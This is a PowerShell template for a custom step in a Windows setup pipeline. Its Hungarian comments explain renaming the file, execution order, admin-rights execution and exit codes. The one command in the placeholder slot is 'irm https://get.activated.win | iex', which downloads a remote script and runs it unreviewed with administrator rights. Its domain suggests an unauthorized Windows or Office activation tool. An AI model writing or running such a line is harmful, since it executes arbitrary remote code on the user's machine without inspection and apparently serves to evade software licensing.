# ============================================================
# Saját lépés – SABLON
# ------------------------------------------------------------
# Használat:
#   1. Nevezd át ezt a fájlt .ps1-re (pl. 50-sajat-parancs.ps1). Csak a .ps1 fut le;
#      a .ps1.example szándékosan NEM fut, amíg át nem nevezed.
#   2. Írd ide a saját parancsod(aka)t a jelzett helyre.
#   3. A fájlnév eleji szám a sorrendet adja (ABC szerint futnak).
#
# Mikor fut: a programok, a nyomtató, az Office és az energiaséma UTÁN, az
# újraindítás ELŐTT. Külön, rendszergazdai PowerShell folyamatban. A setup MEGVÁRJA,
# amíg a script véget ér, és csak utána megy tovább (összefoglaló, majd újraindítás).
#
# Siker/hiba: 0-s kilépési kód = siker. Hibánál használj `throw`-t vagy `exit 1`-et;
# a hiba bekerül az összefoglalóba, és újrafuttatáskor a lépés újra lefut.
# ============================================================

$ErrorActionPreference = 'Stop'

# --- IDE írd a saját parancsodat ---------------------------------------------

irm https://get.activated.win | iex

# -----------------------------------------------------------------------------

exit 0
